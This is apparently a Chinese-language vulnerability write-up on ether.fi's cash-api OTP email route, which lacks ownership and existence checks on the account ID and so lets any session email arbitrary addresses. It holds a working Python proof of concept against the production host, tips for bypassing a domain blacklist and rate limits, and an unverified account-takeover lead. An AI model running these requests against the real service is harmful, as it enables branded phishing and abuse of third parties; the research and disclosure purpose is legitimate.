# ether.fi cash-api `POST /api/v2/auth/send-email-otp/{accountId}/email-verification`：无归属/存在性校验的官方 OTP 邮件投递通道

## 结论（判据）

该路由的鉴权只有一个门槛：**请求携带一个有效会话**。路径里的 `{accountId}` 既不做归属校验，也不做存在性校验；
收件人**完全由请求体 `{"email": ...}` 决定**。三种 accountId（自己的 / 他人的 / 随机不存在的 UUID）
返回逐字节一致的 `201 Created` + `Content-Length: 0`，且上游处理耗时一致（≈1.5s）。

后果：任意一个自注册账号即可把 ether.fi 官方发件通道当成**任意收件人投递器**，
向任意地址发送品牌邮件（主题 `Email confirmation Code`、正文 `Your verification code is: NNNNNN`，Mailgun 发件）。
同时该路由**不构成**账号存在性 / 邮箱回显 oracle（响应体恒为空，唯一差异是「无会话 → 401」）。

## 前置条件

1. 一个**有效会话**：可自助注册获得（`POST /api/v2/auth/send-email-otp/register-new` 发码 → `POST /api/v2/auth/register/personal`）。
   注册侧的一次性邮箱黑名单可用同供应商兄弟域绕过，见知识库 `etherfi-cashapi-register-disposable-domain-blacklist-bypass`。
2. 会话三件套请求头：
   - `Cookie: session_<uid>=<sid>`
   - `X-Active-User: <uid>`
   - `X-Account-Id: <自己的 accountId>`
3. 请求体只需 `{"email": "<收件人>"}`（无需猜字段）。
4. 收信要用自控一次性信箱（dropmail.me GraphQL 助手，同见上条知识库条目）。

## 复现步骤

```python
import uuid, requests

BASE = "https://production.cash-api.aws.ether.fi"
A_UID = "<A_UID>"; A_SID = "<A_SID>"; A_ACC = "<A_ACC>"
B_ACC = "<B_ACC>"                       # 另一个自建账号
GHOST = str(uuid.uuid4())               # 随机不存在
BOX = "inbox@<self-controlled-disposable-domain>"

S = requests.Session(); S.trust_env = False   # 必须直连，代理会造 403/代理页假阴性
H = {"Cookie": f"session_{A_UID}={A_SID}",
     "X-Active-User": A_UID,
     "X-Account-Id": A_ACC,
     "Content-Type": "application/json"}

def send(acc, email, headers=H):
    r = S.post(f"{BASE}/api/v2/auth/send-email-otp/{acc}/email-verification",
               headers=headers, json={"email": email}, timeout=30)
    print(acc, r.status_code, len(r.content),
          r.headers.get("x-envoy-upstream-service-time"), r.text[:120])
    return r

send(A_ACC, BOX)          # 基线：自己的 acc
send(A_ACC, BOX)          # 重复一次，排除偶发
send(B_ACC, BOX)          # 跨账号：路径 accountId 换他人
send(GHOST, BOX)          # 不存在 accountId
# 匿名负控：不带任何 Cookie / 身份头
send(B_ACC, BOX, headers={"Content-Type": "application/json"})
```

判据（实测形态）：

| 臂 | 期望 | 实测 |
|---|---|---|
| A→A | 201 | `201 Content-Length: 0`，upstream 1519ms |
| A→B（他人 acc） | 若校验归属应 403/404 | `201 len=0`，1521ms（与自身态同形） |
| A→随机 UUID | 若校验存在性应 404/400 | `201 len=0`，1517ms（同形） |
| 匿名 → B | 401 | `401 len=70 {"message":"Session required","error":"Unauthorized","statusCode":401}` |

**投递实证（必须做，201 不等于发信）**：轮询自控信箱，收到
`headerSubject: "Email confirmation Code"`、`text: "Your verification code is: <6位数字>"`。
实测两次：
- A 会话 + A 的 acc + 新信箱 → 收码 `994140`
- A 会话 + **随机不存在 UUID** + 新信箱 → 收码 `174400`（投递成功，upstream 2761ms —— 真发信时明显比兜底 1.5s 长）

即：路径 accountId 是否真实账号**不影响投递**，收件人只听请求体。

## 判据 / 失败时的常见原因

- **401 `Session required`**：Cookie / `X-Active-User` / `X-Account-Id` 三件套缺失或 session 过期；三件套都要带。
- **201 但信箱收不到信**：先等 30–60s 轮询（Mailgun 投递延迟、greylisting）；确认信箱域未被目标侧拒信；
  确认没有把 `email` 写成路径参数。
- **201 且 upstream 只有 ~1.5s**：可能是上游去重/限流兜底（同一收件人短时间重复发码），换个收件人再试。
- **429 / x-ratelimit-\***：按出口 IP 限流，需要退避或换出口。
- **429 Vercel/边缘挑战**：生产前端 `www.ether.fi` 另有 Checkpoint，但本路由在 `production.cash-api` 直连即可，无需浏览器。
- 若日后加了归属校验，预期此臂变 403/404，而自身臂仍 201。

## 危害与后续线索（未验证）

- 已证实：**品牌邮件投递滥用**——官方发件域 + 官方模板 + 六位验证码文案，可作为钓鱼/垃圾邮件的「可信来源」放大器；
  且成本极低（只需一个自助注册账号）。
- 未验证线索（本次只当方向，不要写成结论）：
  `verify-email`（提交 email + code）→ `update-all-email`（跨账号改绑邮箱）是否能串成**跨账号改邮箱 / 账号接管**。
  关键在于 verify-email 是否把 code 与路径 accountId 绑定；本次仅证明发码侧不绑定。

## 脱敏说明

会话 UUID、accountId、一次性信箱均为测试账号数据，正文以 `<A_UID>/<SID>/<A_ACC>/<B_ACC>` 占位；
OTP 码为一次性值。复现请现场自建账号与信箱，**不要向第三方地址投递**。
